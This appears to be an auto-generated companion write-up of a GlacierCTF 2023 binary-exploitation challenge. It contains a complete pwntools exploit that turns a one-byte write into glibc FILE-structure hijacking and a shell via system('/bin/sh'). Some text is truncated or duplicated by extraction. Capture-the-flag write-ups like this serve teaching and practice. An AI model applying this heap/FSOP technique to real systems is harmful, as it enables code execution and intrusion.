# Write.Byte.Where

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-63E11985725A3D04`
> Repository: nobodyisnobody/write-ups
> Original path: GlacierCTF.2023/pwn/Write.Byte.Where/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/GlacierCTF.2023/pwn/Write.Byte.Where/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** GlacierCTF.2023
**Difficulty:** 

## Description

was a pwn challenge from GlacierCTF 2023. This is the only challenge I had time to do, as I was busy during this CTF. The other challenges looked great too.. This challenge was a "pwn with only one byte" type of challenge, and it was a bit tricky.

## Concept

was a pwn challenge from GlacierCTF 2023. This is the only challenge I had time to do, as I was busy during this CTF. The other challenges looked great too.. This challenge was a "pwn with only one byte" type of challenge, and it was a bit tricky.

## Objective

Reproduce the documented solution for Write.Byte.Where and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1 - What it is about?
- 2 - So what's next ?
- 3 - The exploit.

## Tools

python, pwntools

## Phases

### analysis: 1 - What it is about?

The challenge is pretty small, so here is the main() (and only) function: The challenge disable buffering on stdin, stderr, and stdoutwith setbuf() It open /proc/self/maps and dump it, so we know the actual mapping of the program and the libs. It even give us a stack address. Then it ask for a 64bit address, and write a char (a single byte) to this address after this, there is a sequence of: getchar(), puts(), getchar(), and exit(0) The program has all protections on, except canary

```bash
Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
    RUNPATH:  b'.'
```

### analysis: 2 - So what's next ?

The way I exploited it is a bit tricky, and discussing with the author, it looks like it's not the "intended way". (But hackers don't care about intended way no?) The program was using an Alpine linux libc: glibc-2.38-2, and the authors only provided the stripped version, and as it was an old version I could not find the debug symbols for it, so it was a bit painful to debug. I did use the glibc-2.38-7 version for developing my exploit, which is the last version, and for which we can found the d

```c
scanf("%c", target);
  getchar();
  puts("Goodbye! (press  Enter  to exit)");
```

**Expected:** return ending a previous input.

### exploitation: 3 - The exploit.

nobodyisnobody still hacking things.*

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'error'

exe = ELF("vuln_patched")
libc = ELF("./libc.so.6")

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "chall.glacierctf.com", "13374"

if args.REMOTE:
  p = remote(host,port)
else:
  p = process([exe.path], aslr=True)
# get various leaks, we only need libc actually.
context.log_level = 'info'
libcl = 0
line = p.recvuntil('\n')
parts = line.split(b'-')
prog = int(parts[0],16)
exe.address = prog
logleak('prog base', exe.address)
while True:
  line = p.recvuntil('\n')
  if ((b'libc.so.6' in line) and (libcl==0)):
    parts = line.split(b'-')
    libcl = int(parts[0],16)
    libc.address = libcl
    logbase()
    break
# get stack leak
stack = int(rcu('extra: ', '\n'),16)
logleak('stack', stack)

# calculate second LSB of address after stdout
val = ((libc.sym['_IO_2_1_stdout_']+0x300) & 0xff00)>>8
# overwrite _IO_buf_end second LSB in stdin
sla('Where: ',  str(libc.sym['_IO_2_1_stdin_']+0x41))
sa('What: ', p8(val))

# build our FSOP payload
# some constants
stdout_lock = libc.address + 0x240710   # _IO_stdfile_1_lock  (symbol not exported)
stdout = libc.sym['_IO_2_1_stdout_']
fake_vtable = libc.sym['_IO_wfile_jumps']-0x18
# our gadget
gadget = libc.address + 0x000000000014a870 # add rdi, 0x10 ; jmp rcx

fake = FileStructure(0)
fake.flags = 0x3b01010101010101
fake._IO_read_end=libc.sym['system']            # the function that we will call: system()
fake._IO_save_base = gadget
fake._IO_write_end=u64(b'/bin/sh'.ljust(8,b'\x00'))  # will be at rdi+0x10
fake._lock=stdout_lock
fake._codecvt= stdout + 0xb8
fake._wide_data = stdout+0x200          # _wide_data just need to points to empty zone
fake.unknown2=p64(0)*2+p64(stdout+0x20)+p64(0)*3+p64(fake_vtable)

# we restore end of stdin that is overwritten in the payload first, then stdout
# we will fill with zeroes in betweend (stderr will be erased, but that works...)
payload = flat({
  5: p64(libc.address+0x240720)+p64(0xffffffffffffffff)+p64(0)+p64(libc.address+0x23e9c0)+p64(0)*3+p64(0x00000000ffffffff)+p64(0)*2+p64(libc.sym['_IO_file_jumps']),
  0xc5d: bytes(fake),
}, filler=b'\x00')
# remote exploit need a pause before sending the payload, because of latency
if args.REMOTE:
  sleep(1)
p.send(payload)
#enjoy shell now
p.interactive()
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `GlacierCTF.2023/pwn/Write.Byte.Where/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/GlacierCTF.2023/pwn/Write.Byte.Where/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
